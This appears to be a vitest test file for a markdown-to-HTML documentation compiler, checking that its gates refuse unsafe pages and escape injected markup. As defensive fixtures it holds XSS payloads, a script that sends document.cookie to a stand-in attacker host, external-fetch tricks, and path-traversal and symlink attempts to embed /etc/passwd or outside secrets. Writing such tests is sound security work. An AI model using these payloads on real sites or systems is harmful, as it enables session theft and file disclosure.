import assert from 'node:assert/strict';
import fs from 'node:fs';
import { test } from 'vitest';
import { checkPageHtml } from '../../packages/cli/cli/check.ts';
import { loadKitCss } from '../../packages/cli/cli/css.ts';
import { ENHANCE_JS, buildMarkdownFile } from '../../packages/cli/cli/page.ts';
import { compileMd } from '../../packages/cli/studio/js/compiler.ts';
import { countOf, readUtf8, wrapBody } from './compiler-pages.ts';
import { collectTagsEventsAndIsland } from './html-scan.ts';
import { dockit, temporaryDirectory } from './run.ts';
import { pageDataAt } from './schemas/page-data.ts';

type GateCase = readonly [label: string, page: string, expectedKit: string, mustHave: string, detail: string];

function gateCases(kit: string): GateCase[] {
  const wrap = (body: string): string => wrapBody(body, kit);
  return [
    ['inline_style', wrap('<p style="color:red">bad</p>'), kit, 'inline style= forbidden', '<p style=>'],
    ['external_img', wrap('<img src="https://evil.test/x.png" alt="x">'), kit, 'external fetch forbidden', '<img src>'],
    ['iframe_tag', wrap('<iframe srcdoc="x"></iframe>'), kit, 'external fetch forbidden', '<iframe>'],
    ['broken_anchor', wrap('<a href="#nonexistent">broken</a>'), kit, 'broken internal link #nonexistent', ''],
    [
      'card_view_mismatch',
      wrap('<a class="dk-card" href="#v"><h3 class="dk-card-title">Card A</h3></a><section class="dk-view" id="v"><h2>View B</h2></section>'),
      kit,
      "card heading 'Card A' != view #v heading 'View B'",
      '',
    ],
    ['missing_kit', '<!doctype html><html><body><h1>No Kit</h1></body></html>', kit, 'missing <style data-doc-kit>', ''],
    ['outdated_kit', wrap('<p>ok</p>'), kit + '/*newer*/', 'kit.css is outdated', ''],
    ['style_import', wrap('<style>@import "https://evil.test/a.css";</style>'), kit, 'external @import in <style>', ''],
    ['style_url', wrap('<style>body{background:url(https://evil.test/bg.png)}</style>'), kit, 'external url(https://evil.test/bg.png) in <style>', ''],
    ['event_handler', wrap('<p onclick="alert(1)">x</p>'), kit, 'script-capable markup forbidden', '<p onclick=>'],
    ['svg_onload', wrap('<svg onload=alert(1)></svg>'), kit, 'script-capable markup forbidden', '<svg onload=>'],
    ['script_url', wrap('<a href=" jav&#x61;script:alert(1)">x</a>'), kit, 'script-capable markup forbidden', '<a href=javascript:>'],
    ['form_action', wrap('<form action="javascript:x"></form>'), kit, 'script-capable markup forbidden', '<form action='],
    ['svg_image', wrap('<svg><image href="https://evil.test/x.png"/></svg>'), kit, 'external fetch forbidden', '<image href>'],
    ['svg_use', wrap('<svg><use xlink:href="https://evil.test/s.svg#a"/></svg>'), kit, 'external fetch forbidden', '<use xlink:href>'],
    ['ping', wrap('<a href="#x" id="x" ping="https://evil.test/p">x</a>'), kit, 'external fetch forbidden', '<a ping>'],
    ['form_post', wrap('<form action="https://evil.test/f"></form>'), kit, 'external fetch forbidden', '<form action>'],
    ['fig_style_url', wrap('<figure class="dk-fig"><div style="background:url(https://evil.test/b.png)"></div></figure>'), kit, 'external fetch forbidden', '<div style=url()>'],
    ['script_fetch', wrap("<script>fetch('https://evil.test/'+document.cookie)</script>"), kit, 'network call in <script>', ''],
  ];
}

function assertOneGateProblem([label, htmlDoc, expectedKit, mustHave, detail]: GateCase): void {
  const problems = checkPageHtml(htmlDoc, expectedKit);
  assert.equal(problems.length, 1, `${label}: expected exactly 1 problem, got ${JSON.stringify(problems)}`);
  const [problem = ''] = problems;
  assert.ok(problem.includes(mustHave), `${label}: unexpected message ${JSON.stringify(problem)}`);
  if (detail) assert.ok(problem.includes(detail), `${label}: missing detail ${JSON.stringify(detail)} in ${JSON.stringify(problem)}`);
}

test('security and consistency gates refuse bad pages', () => {
  const kit = loadKitCss();
  const cases = gateCases(kit);
  assert.equal(cases.length, 19);
  for (const gateCase of cases) assertOneGateProblem(gateCase);
  const figureWithItsOwnInlineStyle = wrapBody('<figure class="dk-fig"><svg><rect style="fill:red"/></svg></figure>', kit);
  assert.deepEqual(checkPageHtml(figureWithItsOwnInlineStyle, kit), []);
});

const INJECTION_PATHS =
    '# Paths\n\n' +
    '![<img src=x onerror=alert(1)>](data:image/png;base64,iVBORw0KGgo=)\n\n' +
    '<div onclick="alert(1)">Click</div>\n\n' +
    '<section>\n<script>alert(1)</script>\n</section>\n\n' +
    '<div class="ok">Safe <b>raw</b> HTML stays markup.</div>\n\n' +
    'Inline <span onmouseover="alert(1)">hover</span>, <svg/onload=alert(1)></svg> and <kbd>K</kbd>.\n\n' +
    '![logo](logo.svg)\n\n' +
    '![clean](clean.svg)\n\n' +
    ':::glossary\n' +
    '- Payload: <!-- <script> breaks pages that stop at the first `<`\n' +
    ':::\n\n' +
    '[Tip]{tip="<!--<script>"} and Payload.\n';

function buildTheInjectionPaths(kit: string): string {
  const root = temporaryDirectory('dockit-compiler-');
  fs.writeFileSync(`${root}/logo.svg`, '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(2)</script></svg>');
  fs.writeFileSync(`${root}/clean.svg`, '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1"><rect width="1" height="1"/></svg>');
  const source = `${root}/paths.md`;
  fs.writeFileSync(source, INJECTION_PATHS);
  return buildMarkdownFile(source, { kitCss: kit });
}

function assertUnsafeMarkupIsText(out: string): void {
  assert.ok(out.includes('<figcaption>&lt;img src=x onerror=alert(1)&gt;</figcaption>'), '(a) alt is escaped in the caption');
  assert.ok(out.includes('&lt;div onclick='), '(c) unsafe raw HTML is shown as text');
  assert.ok(out.includes('<div class="ok">Safe <b>raw</b> HTML stays markup.</div>'), 'safe raw HTML still passes');
  assert.ok(out.includes('<kbd>K</kbd>'));
  assert.ok(out.includes('&lt;span onmouseover='), '(c) unsafe inline HTML is shown as text');
  assert.ok(out.includes('<img src="data:image/svg+xml;base64,'), 'an SVG that can run script is embedded as an image');
  assert.ok(out.includes('<figure class="dk-fig" role="img" aria-label="clean"><svg'), 'a clean SVG is still inlined');
}

test('generated html has no markup injection paths', () => {
  const kit = loadKitCss();
  const out = buildTheInjectionPaths(kit);
  const found = collectTagsEventsAndIsland(out);
  assert.deepEqual(found.events, [], 'no event-handler attribute reaches the page');
  assert.equal(found.tags.filter(tag => tag === 'script').length, 2, 'only the data island and the page script are scripts');
  assertUnsafeMarkupIsText(out);
  assert.ok(!found.island.includes('<'), "(d) the JSON data island holds no '<' at all");
  assert.ok(String(pageDataAt(found.island, ['glossary', 0, 'desc'])).includes('<!-- <script>'));
  assert.deepEqual(checkPageHtml(out, kit), [], 'the built page passes dockit check');
});

const jsonUnicodeEscaped = (text: string): string => [...text].map(char => ('"<>o'.includes(char) ? '\\' + 'u' + char.charCodeAt(0).toString(16).padStart(4, '0') : char)).join('');

test('raw html cannot take an id the reader script looks up, so it cannot stand in for the data island', () => {
  const payload = jsonUnicodeEscaped('"><img src=x onerror=alert(1)>');
  const markdown =
    '# Ids\n\n' +
    `<div id="dk-data" hidden>{"glossary":[{"id":"${payload}","term":"x","desc":"y"}],"search":[{"q":"a","href":"${payload}"}]}</div>\n\n` +
    '<div id="all">a</div>\n\n' +
    '<section id=dk-drawer-list>b</section>\n\n' +
    '<div id="&#100;k-search">c</div>\n\n' +
    'Inline <span id=\'dk-balloon\'>d</span>.\n\n' +
    '<div id="mine" class="dk-data">kept</div>\n';
  const out = compileMd(markdown, 'ids.md', { kitJs: ENHANCE_JS }).fullHtml;
  assert.equal(countOf(out, 'id="dk-data"'), 1, "only the page's own data island has the id");
  for (const shownAsText of ['&lt;div id="dk-data"', '&lt;div id="all"', '&lt;section id=dk-drawer-list', '&lt;div id="&amp;#100;k-search"', '&lt;span id=\'dk-balloon\'']) {
    assert.ok(out.includes(shownAsText), shownAsText);
  }
  assert.ok(out.includes('<div id="mine" class="dk-data">kept</div>'), 'other ids and classes still pass');
});

test('a view named after an id the reader script looks up gets a suffix, as a heading does', () => {
  const markdown = '# Views\n\n:::glossary\n- PR: pull request\n:::\n\nSee PR.\n\n:::view dk-data\nx\n:::\n\n:::view All\ny\n:::\n\n:::view mine\nz\n:::\n';
  const out = compileMd(markdown, 'views.md', { kitJs: ENHANCE_JS }).fullHtml;
  assert.equal(countOf(out, 'id="dk-data"'), 1, "only the page's own data island has the id");
  assert.equal(countOf(out, 'id="all"'), 1, "the all-on-one-page target stays the reader's");
  for (const id of ['dk-data-2', 'all-2', 'mine']) assert.ok(out.includes(`<section class="dk-view" id="${id}">`), id);
  assert.ok(out.includes('<a class="dk-tab" href="#dk-data-2">'), 'the tab follows the view');
});

function writeImageFiles(root: string, doc: string, png: Buffer): void {
  fs.mkdirSync(`${doc}/img`, { recursive: true });
  fs.writeFileSync(`${doc}/img/ok.png`, png);
  fs.writeFileSync(`${doc}/img/logo.svg`, '<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg"></svg>');
  fs.writeFileSync(`${root}/secret.png`, Buffer.concat([png, Buffer.from('OUTSIDE-SECRET')]));
  fs.writeFileSync(`${doc}/fake.png`, 'password=OUTSIDE-SECRET');
  fs.writeFileSync(`${doc}/notes.txt`, 'OUTSIDE-SECRET');
  fs.writeFileSync(`${doc}/big.png`, Buffer.concat([png, Buffer.alloc(6 * 1024 * 1024)]));
  fs.symlinkSync(`${root}/secret.png`, `${doc}/link.png`);
}

function writeImageTree(root: string, png: Buffer): string {
  const doc = `${root}/doc`;
  writeImageFiles(root, doc, png);
  fs.writeFileSync(
    `${doc}/page.md`,
    '# Images\n\n' +
      '![ok](img/ok.png)\n\n' +
      '![logo](img/logo.svg)\n\n' +
      `![abs](${root}/secret.png)\n\n` +
      '![up](../secret.png)\n\n' +
      '![sneaky](img/../../secret.png)\n\n' +
      '![link](link.png)\n\n' +
      '![fake](fake.png)\n\n' +
      '![notes](notes.txt)\n\n' +
      '![big](big.png)\n\n' +
      'Inline ![iabs](/etc/passwd) and ![ilink](link.png).\n',
  );
  return doc;
}

function assertOnlyTheTreeIsEmbedded(out: string, png: Buffer): void {
  assert.ok(out.includes(`<img src="data:image/png;base64,${png.toString('base64')}" alt="ok">`));
  assert.ok(out.includes('<figure class="dk-fig" role="img" aria-label="logo"><svg'), 'an SVG in the tree is still inlined');
  assert.ok(!out.includes(Buffer.from('OUTSIDE-SECRET').toString('base64').slice(0, 12)), 'no outside bytes are embedded');
  assert.ok(!out.includes('OUTSIDE-SECRET'), 'no outside text is embedded');
  assert.equal(countOf(out, 'data:image/'), 1, 'only the one real image in the tree is embedded');
}

function assertTheRefusedImagesKeepTheirAltText(out: string): void {
  for (const alt of ['abs', 'up', 'sneaky', 'link', 'fake', 'notes', 'big']) assert.ok(out.includes(`<p>${alt}</p>`), `a refused block image keeps its alt text: ${alt}`);
  assert.ok(out.includes('Inline iabs and ilink.'));
  for (const refused of ['secret.png', '/etc/passwd']) assert.ok(!out.includes(refused), 'a refused path is not echoed into the page');
}

function assertTheRefusedImagesAreNamed(stderr: string): void {
  for (const altPath of ['secret.png', 'link.png', 'fake.png', 'notes.txt', 'big.png', '/etc/passwd']) assert.ok(stderr.includes(altPath), `a refused image is named on stderr: ${altPath}`);
  assert.ok(stderr.includes('warning'));
}

test('local images are confined to the source tree', () => {
  const png = Buffer.concat([Buffer.from('\u0089PNG\r\n\u001a\n', 'latin1'), Buffer.from('\u0000\u0000\u0000\rIHDR', 'latin1'), Buffer.alloc(17)]);
  const root = temporaryDirectory('dockit-compiler-');
  const doc = writeImageTree(root, png);
  const result = dockit(['html', `${doc}/page.md`, '-o', `${root}/out.html`]);
  const out = result.code === 0 ? readUtf8(`${root}/out.html`) : '';
  assert.equal(result.code, 0, result.stderr + result.stdout);
  assertOnlyTheTreeIsEmbedded(out, png);
  assertTheRefusedImagesKeepTheirAltText(out);
  assertTheRefusedImagesAreNamed(result.stderr);
});
